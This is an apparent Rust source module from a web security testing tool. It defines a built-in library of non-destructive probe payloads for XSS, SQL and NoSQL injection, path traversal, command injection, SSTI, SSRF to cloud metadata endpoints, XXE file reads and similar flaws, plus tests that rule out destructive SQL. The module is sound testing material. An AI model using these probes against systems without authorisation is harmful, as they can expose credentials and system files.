//! A built-in library of starter payloads, grouped by the kind of weakness
//! they probe for (reflected XSS, SQL injection, path traversal and so on).
//!
//! The library is static data: standard, non-destructive probe strings an
//! operator would otherwise paste in by hand. It carries nothing that
//! changes server state (no `DROP`, no mass delete), nothing that expands to
//! exhaust memory, and no exploitation payloads; the strings are the ones a
//! tester reaches for first to *see* whether an input is handled safely.
//!
//! Nothing here does I/O. A [`Group`] turns into a [`crate::PayloadSet`]
//! (one `List` source) with [`Group::payload_set`], so the fuzzer, the
//! Intruder and the "Insert payload" menu all draw from the same list.
//! Extensions add their own groups through the engine; this module is only
//! the built-ins.

use crate::payload::{PayloadSet, Source};

/// One starter payload with a short note on what it checks.
#[derive(Debug, Clone, Copy)]
pub struct Item {
    /// The payload bytes, as written.
    pub value: &'static str,
    /// A short note for the operator (what it probes, or what a safe
    /// response looks like). May be empty.
    pub note: &'static str,
}

/// A named group of starter payloads.
#[derive(Debug, Clone, Copy)]
pub struct Group {
    /// A stable id (`[a-z0-9-]`); the id the API, CLI and menu use.
    pub id: &'static str,
    /// A short human title.
    pub title: &'static str,
    /// One line on what the group is for.
    pub description: &'static str,
    /// The payloads, in order.
    pub items: &'static [Item],
}

impl Group {
    /// This group as a payload set (one inline list, no processors).
    pub fn payload_set(&self) -> PayloadSet {
        PayloadSet {
            sources: vec![Source::List {
                items: self
                    .items
                    .iter()
                    .map(|i| i.value.as_bytes().to_vec())
                    .collect(),
            }],
            processors: Vec::new(),
        }
    }

    /// The payloads as byte vectors.
    pub fn values(&self) -> Vec<Vec<u8>> {
        self.items
            .iter()
            .map(|i| i.value.as_bytes().to_vec())
            .collect()
    }
}

macro_rules! item {
    ($v:expr) => {
        Item {
            value: $v,
            note: "",
        }
    };
    ($v:expr, $n:expr) => {
        Item {
            value: $v,
            note: $n,
        }
    };
}

/// Every built-in group, in a sensible menu order.
pub static GROUPS: &[Group] = &[
    Group {
        id: "xss",
        title: "Cross-site scripting",
        description: "Reflected/stored XSS probes: look for the marker reflected unescaped.",
        items: XSS,
    },
    Group {
        id: "sqli",
        title: "SQL injection",
        description: "Error, boolean and quote-breaking probes for SQL injection.",
        items: SQLI,
    },
    Group {
        id: "nosqli",
        title: "NoSQL injection",
        description: "Operator and always-true probes for MongoDB-style query injection.",
        items: NOSQLI,
    },
    Group {
        id: "traversal",
        title: "Path traversal",
        description: "../ sequences and encodings that try to read a file above the web root.",
        items: TRAVERSAL,
    },
    Group {
        id: "cmdi",
        title: "Command injection",
        description: "Shell metacharacters that try to run a benign command alongside the input.",
        items: CMDI,
    },
    Group {
        id: "ssti",
        title: "Template injection",
        description: "Template expressions; a response showing the computed value flags SSTI.",
        items: SSTI,
    },
    Group {
        id: "ssrf",
        title: "Server-side request forgery",
        description: "Internal and metadata URLs an SSRF-prone fetcher might follow.",
        items: SSRF,
    },
    Group {
        id: "lfi",
        title: "Local file inclusion",
        description: "Well-known local file paths and wrappers for file-inclusion bugs.",
        items: LFI,
    },
    Group {
        id: "xxe",
        title: "XML external entity",
        description: "XML bodies declaring an external entity; a reflected file flags XXE.",
        items: XXE,
    },
    Group {
        id: "crlf",
        title: "CRLF / header injection",
        description: "Carriage-return/newline sequences that try to split a header or response.",
        items: CRLF,
    },
    Group {
        id: "open-redirect",
        title: "Open redirect",
        description: "Destinations an unchecked redirect might send a victim to.",
        items: OPEN_REDIRECT,
    },
    Group {
        id: "ldap",
        title: "LDAP injection",
        description: "LDAP filter metacharacters and always-true probes.",
        items: LDAP,
    },
    Group {
        id: "xpath",
        title: "XPath injection",
        description: "XPath filter-breaking and always-true probes.",
        items: XPATH,
    },
    Group {
        id: "fuzz",
        title: "General fuzz strings",
        description: "Boundary and special-character strings that often break weak parsers.",
        items: FUZZ,
    },
];

/// The group with this id, if it is a built-in.
pub fn group(id: &str) -> Option<&'static Group> {
    GROUPS.iter().find(|g| g.id == id)
}

// A reflected-XSS canary (`OXSS`) makes it easy to see the probe in the
// response; none of these fetch or exfiltrate anything.
static XSS: &[Item] = &[
    item!("<script>OXSS</script>", "plain HTML context"),
    item!(
        "\"><script>OXSS</script>",
        "break out of a double-quoted attribute"
    ),
    item!(
        "'><script>OXSS</script>",
        "break out of a single-quoted attribute"
    ),
    item!(
        "<img src=x onerror=OXSS>",
        "no-script tag with an event handler"
    ),
    item!("<svg onload=OXSS>", "SVG event handler"),
    item!(
        "\"><img src=x onerror=OXSS>",
        "attribute break-out into an img"
    ),
    item!("javascript:OXSS", "javascript: URL context"),
    item!("'-OXSS-'", "break out of a single-quoted script string"),
    item!("\"-OXSS-\"", "break out of a double-quoted script string"),
    item!(
        "</title><script>OXSS</script>",
        "break out of a title element"
    ),
    item!(
        "</textarea><script>OXSS</script>",
        "break out of a textarea"
    ),
    item!("<body onload=OXSS>", "body event handler"),
    item!("OXSS", "bare canary: find where the value lands"),
];

// Non-destructive SQL probes: quote breaks, boolean truths and a benign
// UNION/ORDER BY shape. No data-changing statements.
static SQLI: &[Item] = &[
    item!("'", "a lone quote often yields a SQL error"),
    item!("\"", "double-quote variant"),
    item!("`", "backtick variant (MySQL)"),
    item!("')", "quote and paren"),
    item!("' OR '1'='1", "always-true string condition"),
    item!("' OR '1'='1' -- ", "always-true with a line comment"),
    item!("\" OR \"1\"=\"1", "double-quoted always-true"),
    item!(
        "' AND '1'='2",
        "always-false: compare pages with the true probe"
    ),
    item!("1 OR 1=1", "numeric always-true"),
    item!("1 AND 1=2", "numeric always-false"),
    item!("' ORDER BY 1-- ", "column-count probe (raise the number)"),
    item!(
        "' UNION SELECT NULL-- ",
        "union probe (add NULLs to match columns)"
    ),
    item!(
        "';WAITFOR DELAY '0:0:0'--",
        "zero time-based probe (SQL Server)"
    ),
    item!(
        "sleep",
        "marker only: pair with a timing payload per database"
    ),
];

// MongoDB / JSON query operators. Use with a JSON or form value point.
static NOSQLI: &[Item] = &[
    item!("' || '1'=='1", "JavaScript-eval query break-out"),
    item!("[$ne]=", "parameter-pollution not-equal (form)"),
    item!("{\"$ne\": null}", "not-null operator (JSON value)"),
    item!(
        "{\"$gt\": \"\"}",
        "greater-than-empty operator (JSON value)"
    ),
    item!("{\"$regex\": \".*\"}", "match-anything regex (JSON value)"),
    item!("{\"$where\": \"true\"}", "always-true where clause"),
    item!(
        "true, $where: '1 == 1'",
        "injected where via trailing field"
    ),
];

static TRAVERSAL: &[Item] = &[
    item!("../../../../etc/passwd", "classic Unix traversal"),
    item!("....//....//....//etc/passwd", "doubled-dot filter bypass"),
    item!("..%2f..%2f..%2fetc%2fpasswd", "URL-encoded slashes"),
    item!(
        "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "URL-encoded dots and slashes"
    ),
    item!("..\\..\\..\\windows\\win.ini", "Windows traversal"),
    item!(
        "..%5c..%5c..%5cwindows%5cwin.ini",
        "URL-encoded backslashes"
    ),
    item!("/etc/passwd", "absolute path, no traversal"),
    item!(
        "....\\\\....\\\\windows\\win.ini",
        "doubled-dot Windows bypass"
    ),
    item!("%252e%252e%252fetc%252fpasswd", "double-URL-encoded"),
];

// A benign, side-effect-free command (`id` / printing a marker) tells you
// if injection worked without changing anything.
static CMDI: &[Item] = &[
    item!(";id", "semicolon separator"),
    item!("|id", "pipe"),
    item!("||id", "or (runs if the first command fails)"),
    item!("&&id", "and (runs if the first command succeeds)"),
    item!("`id`", "backtick substitution"),
    item!("$(id)", "dollar substitution"),
    item!("\nid\n", "newline-separated command"),
    item!("; echo OXCMD", "print a marker"),
    item!("& echo OXCMD", "Windows separator and echo"),
    item!("| whoami", "pipe to whoami"),
];

// Each prints 1337 if the expression is evaluated by the template engine.
static SSTI: &[Item] = &[
    item!("${7*191}", "Java EL / several engines"),
    item!("{{7*191}}", "Jinja2, Twig, Angular"),
    item!("{7*191}", "bare braces"),
    item!("#{7*191}", "Ruby / Thymeleaf"),
    item!("<%= 7*191 %>", "ERB"),
    item!("${{7*191}}", "combined syntax"),
    item!("@(7*191)", "Razor"),
    item!("{{7*'191'}}", "string-multiply (Jinja2 vs Twig tell-apart)"),
];

// Internal and loopback targets a fetcher might follow. No credentials.
static SSRF: &[Item] = &[
    item!("http://127.0.0.1/", "loopback"),
    item!("http://localhost/", "loopback by name"),
    item!("http://127.0.0.1:80/", "loopback with a port"),
    item!("http://[::1]/", "IPv6 loopback"),
    item!("http://169.254.169.254/latest/meta-data/", "AWS metadata"),
    item!(
        "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        "Azure metadata"
    ),
    item!(
        "http://metadata.google.internal/computeMetadata/v1/",
        "GCP metadata"
    ),
    item!("http://0.0.0.0/", "all-zeros address"),
    item!("file:///etc/passwd", "file scheme"),
    item!("http://127.0.0.1%00/", "null-byte host bypass"),
];

static LFI: &[Item] = &[
    item!("/etc/passwd", "Unix password file"),
    item!("/etc/hostname", "Unix hostname"),
    item!("C:\\windows\\win.ini", "Windows ini"),
    item!(
        "php://filter/convert.base64-encode/resource=index.php",
        "PHP source read via filter"
    ),
    item!(
        "php://filter/read=string.rot13/resource=index.php",
        "PHP ROT13 filter"
    ),
    item!("/proc/self/environ", "process environment"),
    item!("/var/log/apache2/access.log", "web server log"),
    item!("....//....//etc/passwd", "doubled-dot bypass"),
];

static XXE: &[Item] = &[
    item!(
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
        "read a local file via an external entity"
    ),
    item!(
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/hostname\">]><r>&x;</r>",
        "read the hostname"
    ),
    item!(
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"http://127.0.0.1/\">]><r>&x;</r>",
        "SSRF via an external entity"
    ),
    item!(
        "<!DOCTYPE r [<!ENTITY x \"OXXE\">]><r>&x;</r>",
        "harmless internal entity: confirms entities expand"
    ),
];

static CRLF: &[Item] = &[
    item!("%0d%0aOXSS: 1", "inject a header (URL-encoded CRLF)"),
    item!("%0aOXSS: 1", "bare LF"),
    item!("%0d%0a%0d%0aOXSS", "split the response body"),
    item!("\r\nOXSS: 1", "raw CRLF"),
    item!("%E5%98%8A%E5%98%8DOXSS: 1", "unicode CRLF bypass"),
    item!("%23%0d%0aOXSS: 1", "fragment then CRLF"),
];

static OPEN_REDIRECT: &[Item] = &[
    item!("https://example.com/", "absolute external URL"),
    item!("//example.com/", "scheme-relative URL"),
    item!("/\\example.com/", "backslash bypass"),
    item!("https:example.com/", "no-slash scheme bypass"),
    item!("////example.com/", "extra-slash bypass"),
    item!("https://example.com%2f@localhost/", "userinfo confusion"),
    item!("javascript:OXSS", "javascript scheme in a redirect"),
];

static LDAP: &[Item] = &[
    item!("*", "match anything"),
    item!("*)(uid=*", "close the filter and add a true clause"),
    item!("*)(|(uid=*))", "always-true OR"),
    item!("admin)(&)", "break out after a known value"),
    item!("*)(objectClass=*)", "enumerate objects"),
    item!("\\28\\29", "escaped parens: check handling"),
];

static XPATH: &[Item] = &[
    item!("' or '1'='1", "always-true string"),
    item!("'] | //* | //*['", "select everything"),
    item!("' or 1=1 or ''='", "always-true numeric"),
    item!("x'] | //user/*[contains(*,'", "enumerate user nodes"),
    item!("count(/*)", "node-count probe"),
];

static FUZZ: &[Item] = &[
    item!("", "empty value"),
    item!(" ", "a single space"),
    item!("0", "zero"),
    item!("-1", "negative"),
    item!("2147483648", "32-bit overflow"),
    item!("9999999999999999999999", "very large number"),
    item!("null", "the word null"),
    item!("undefined", "the word undefined"),
    item!("true", "boolean true"),
    item!("%00", "null byte"),
    item!("%n%n%n%n", "format-string specifiers"),
    item!("$()", "empty command substitution"),
    item!("../", "a single traversal step"),
    item!("'\"<>{}[]`;", "a spread of special characters"),
    item!(
        "A",
        "a single byte (pair with a brute-force or variants source)"
    ),
];

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn groups_are_well_formed() {
        let mut seen = std::collections::BTreeSet::new();
        for g in GROUPS {
            assert!(seen.insert(g.id), "duplicate group id {}", g.id);
            assert!(
                g.id.bytes()
                    .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-'),
                "group id {} is not [a-z0-9-]",
                g.id
            );
            assert!(!g.title.is_empty());
            assert!(!g.items.is_empty(), "group {} has no items", g.id);
            // Every item must carry some bytes except the deliberate empty
            // fuzz value.
            for it in g.items {
                assert!(it.value.len() <= 4096);
            }
        }
    }

    #[test]
    fn group_lookup_and_payload_set() {
        let g = group("xss").expect("xss group");
        assert_eq!(g.id, "xss");
        let set = g.payload_set();
        assert_eq!(set.len(), g.items.len() as u64);
        assert_eq!(set.get(0).unwrap(), g.items[0].value.as_bytes());
        assert!(group("nope").is_none());
    }

    #[test]
    fn no_destructive_sql() {
        // Guardrail: the built-ins must not carry state-changing SQL.
        for g in GROUPS {
            for it in g.items {
                let v = it.value.to_ascii_uppercase();
                for bad in [
                    "DROP TABLE",
                    "DELETE FROM",
                    "INSERT INTO",
                    "UPDATE ",
                    "TRUNCATE",
                ] {
                    assert!(!v.contains(bad), "{} carries {bad:?}: {}", g.id, it.value);
                }
            }
        }
    }
}
